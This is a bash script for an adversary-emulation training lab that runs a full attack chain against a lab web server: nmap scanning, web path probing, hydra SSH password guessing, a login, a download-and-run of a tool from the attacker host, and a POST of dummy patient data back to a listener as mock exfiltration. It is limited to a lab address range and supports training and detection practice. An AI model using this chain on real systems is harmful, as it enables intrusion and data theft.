#!/usr/bin/env bash
# run-attack-chain.sh - LAB-ONLY adversary emulation for lab 05-04, run on ATT01 against WEB01.
# Steps: 1 scan, 2 web probing, 3 SSH password guessing (tiny wordlist), 4 log-in, 5 tool download
# from ATT01's own web server, 6 POST of DUMMY data back to ATT01. Refuses non-lab targets.
# Usage: bash run-attack-chain.sh 10.0.110.30 ../data/wordlist-lab.txt
set -euo pipefail
T="${1:?target}"; WL="${2:?wordlist}"
[[ "$T" == 10.0.110.* ]] || { echo "REFUSED: $T outside lab range 10.0.110.0/24" >&2; exit 3; }
log() { echo "$(date -u +%FT%TZ) STEP $*" | tee -a attack-steps.log; }
for t in nmap hydra curl sshpass python3; do command -v "$t" >/dev/null || { echo "missing $t" >&2; exit 2; }; done

log "1 reconnaissance: nmap"
nmap -sS -sV -p 1-1024 "$T" -oN step1-nmap.txt >/dev/null

log "2 web probing: requests to common admin paths"
for p in /admin /login /.git/HEAD /backup.zip /phpmyadmin/; do curl -s -o /dev/null -A "Mozilla/5.0 (lab-scanner)" "http://$T$p"; done

log "3 credential access: SSH password guessing against user webadmin"
hydra -l webadmin -P "$WL" -t 2 -f "ssh://$T" -o step3-hydra.txt >/dev/null 2>&1 || true
PW="$(grep -o 'password: .*' step3-hydra.txt | head -1 | cut -d' ' -f2- || true)"
[[ -n "$PW" ]] || { log "3 no password found - set webadmin's password to a word from the list"; exit 4; }

mkdir -p tools && printf '#!/bin/sh\necho "lab tool - harmless"\n' > tools/sysinfo.sh
( cd tools && python3 -m http.server 8000 --bind 10.0.110.66 >/dev/null 2>&1 ) &
SRV=$!
nc_pid=""
python3 - <<'PY' &
import http.server, socketserver
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0)); body = self.rfile.read(n)
        open("received-exfil.bin", "ab").write(body); self.send_response(200); self.end_headers()
    def log_message(self, *a): pass
socketserver.TCPServer(("10.0.110.66", 8443), H).serve_forever()
PY
nc_pid=$!
sleep 1

log "4 initial access with valid account; 5 tool transfer; 6 exfiltration of DUMMY data"
SSHPASS="$PW" sshpass -e ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "webadmin@$T" \
  'id; uname -a; curl -s -o /tmp/sysinfo.sh http://10.0.110.66:8000/sysinfo.sh; sh /tmp/sysinfo.sh;
   curl -s -X POST --data-binary @/srv/dummy/patients-dummy.csv http://10.0.110.66:8443/upload; rm -f /tmp/sysinfo.sh' \
  | tee step4-session.txt
kill "$SRV" "$nc_pid" 2>/dev/null || true
log "done - see attack-steps.log for the red-team timeline"
